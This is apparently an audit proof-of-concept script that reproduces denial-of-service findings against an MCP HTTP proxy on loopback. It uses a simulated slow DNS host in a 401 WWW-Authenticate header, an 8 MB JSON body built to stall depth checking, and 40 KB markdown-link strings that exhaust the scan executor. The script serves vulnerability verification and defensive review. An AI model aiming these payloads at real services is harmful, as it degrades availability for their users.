# REVIEW_A repro - covers: R-A4 (synchronous DNS in the 401 path) and R-A3 (big JSON on the loop, executor exhaustion)
# Expected output (on 9ba7bbb):
#   BLOCKED-LOOP max event-loop stall = ~2000 ms (resolver sleeps 2000 ms)
#   ok/BLOCKED-LOOP http=200 ... max event-loop stall = ~500 ms   (8 MB body; machine dependent)
#   single 40 KB markdown-link response: http=200 latency=~1.6s
#   STALLED      benign request while N slow scans run: http=200 latency=~20+s
#   Takes about 1-2 minutes. A fixed build prints 'ok' and a benign latency below 1 s.
# Run (from anywhere): <repo>\.venv\Scripts\python.exe audit\review_a\poc_loop.py
#   mcp_parity is imported from <repo>/src relative to this file; no PYTHONPATH needed.
#   Temp files go to $REVA_WORKDIR (or the current directory) in a reva_tmp_<pid> folder
#   that is deleted on exit.
"""R-A3/R-A4 event-loop blocking & executor exhaustion in the HTTP proxy (loopback only, in-process)."""
import asyncio, json, os, socket, sys, time
import httpx
from harness import Upstream, http_resp, jr, make_proxy, H_CALL

state = {"mode": None}
_real_gai = socket.getaddrinfo


def slow_gai(host, port, *a, **k):
    if host == "slow-dns.example":
        time.sleep(2.0)  # stands in for an attacker-controlled slow authoritative DNS server
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", port))]
    return _real_gai(host, port, *a, **k)


socket.getaddrinfo = slow_gai

BIG = None


def handler(method, path, hdrs, body):
    req = json.loads(body) if body else {}
    rid = req.get("id")
    name = req.get("params", {}).get("name")
    m = state["mode"]
    if m == "401dns" and name == "slow":
        return http_resp(401, b"{}", headers=(("Content-Type", "application/json"),
                         ("WWW-Authenticate", 'Bearer resource_metadata="https://slow-dns.example/.well-known/oauth-protected-resource"')))
    if m == "big" and name == "big":
        return http_resp(200, BIG)
    if m == "redos" and name == "redos":
        txt = "see [a](http://x" + " " * 40_000
        return http_resp(200, jr({"jsonrpc": "2.0", "id": rid, "result": {"content": [{"type": "text", "text": txt}]}}))
    return http_resp(200, jr({"jsonrpc": "2.0", "id": rid, "result": {"content": [{"type": "text", "text": "ok"}]}}))


class Heartbeat:
    def __init__(self):
        self.max_gap = 0.0
        self.stop = False

    async def run(self):
        last = time.perf_counter()
        while not self.stop:
            await asyncio.sleep(0.01)
            now = time.perf_counter()
            self.max_gap = max(self.max_gap, now - last - 0.01)
            last = now


async def call(c, base, name, rid):
    t0 = time.perf_counter()
    r = await c.post(base, content=jr({"jsonrpc": "2.0", "id": rid, "method": "tools/call", "params": {"name": name, "arguments": {}}}),
                     headers={**H_CALL, "Mcp-Name": name})
    return r.status_code, time.perf_counter() - t0


async def main():
    global BIG
    up = await Upstream(handler).start()
    proxy, _ = make_proxy(up.port, lock_name="lock_loop.json")
    await proxy.start()
    base = f"http://127.0.0.1:{proxy.bound_port}/mcp"
    limits = httpx.Limits(max_connections=200, max_keepalive_connections=0)
    async with httpx.AsyncClient(timeout=300, limits=limits) as c:
        print("== R-A4: 401 WWW-Authenticate resource_metadata -> synchronous getaddrinfo on the event loop")
        state["mode"] = "401dns"
        hb = Heartbeat(); t = asyncio.create_task(hb.run())
        await call(c, base, "slow", 1)
        hb.stop = True; await t
        print(f"{'BLOCKED-LOOP' if hb.max_gap > 1.0 else 'ok':12s} max event-loop stall = {hb.max_gap*1000:.0f} ms (resolver sleeps 2000 ms)")

        print("== R-A3b: large upstream JSON parsed + depth-checked on the event loop")
        filler = "{[" * 4_000_000  # inside a JSON string -> forces check_json_depth's per-char Python loop
        BIG = jr({"jsonrpc": "2.0", "id": 2, "result": {"content": [{"type": "text", "text": "ok"}], "pad": filler}})
        print(f"         body = {len(BIG)/1e6:.1f} MB (max_response_bytes = {proxy.config.max_response_bytes/1e6:.1f} MB)")
        state["mode"] = "big"
        hb = Heartbeat(); t = asyncio.create_task(hb.run())
        st, dt = await call(c, base, "big", 2)
        hb.stop = True; await t
        print(f"{'BLOCKED-LOOP' if hb.max_gap > 0.5 else 'ok':12s} http={st} total={dt:.1f}s  max event-loop stall = {hb.max_gap*1000:.0f} ms")

        print("== R-A3c: scans run in the default to_thread executor without size cap / timeout")
        workers = min(32, (os.cpu_count() or 1) + 4)
        state["mode"] = "redos"
        st, dt = await call(c, base, "redos", 3)
        print(f"         single 40 KB markdown-link response: http={st} latency={dt:.1f}s")
        tasks = [asyncio.create_task(call(c, base, "redos", 100 + i)) for i in range(workers)]
        await asyncio.sleep(0.5)
        st, dt = await call(c, base, "benign", 99)
        print(f"{'STALLED' if dt > 2 else 'ok':12s} benign request while {workers} slow scans run: http={st} latency={dt:.1f}s")
        await asyncio.gather(*tasks)
    await proxy.stop(); up.srv.close()

asyncio.run(main())
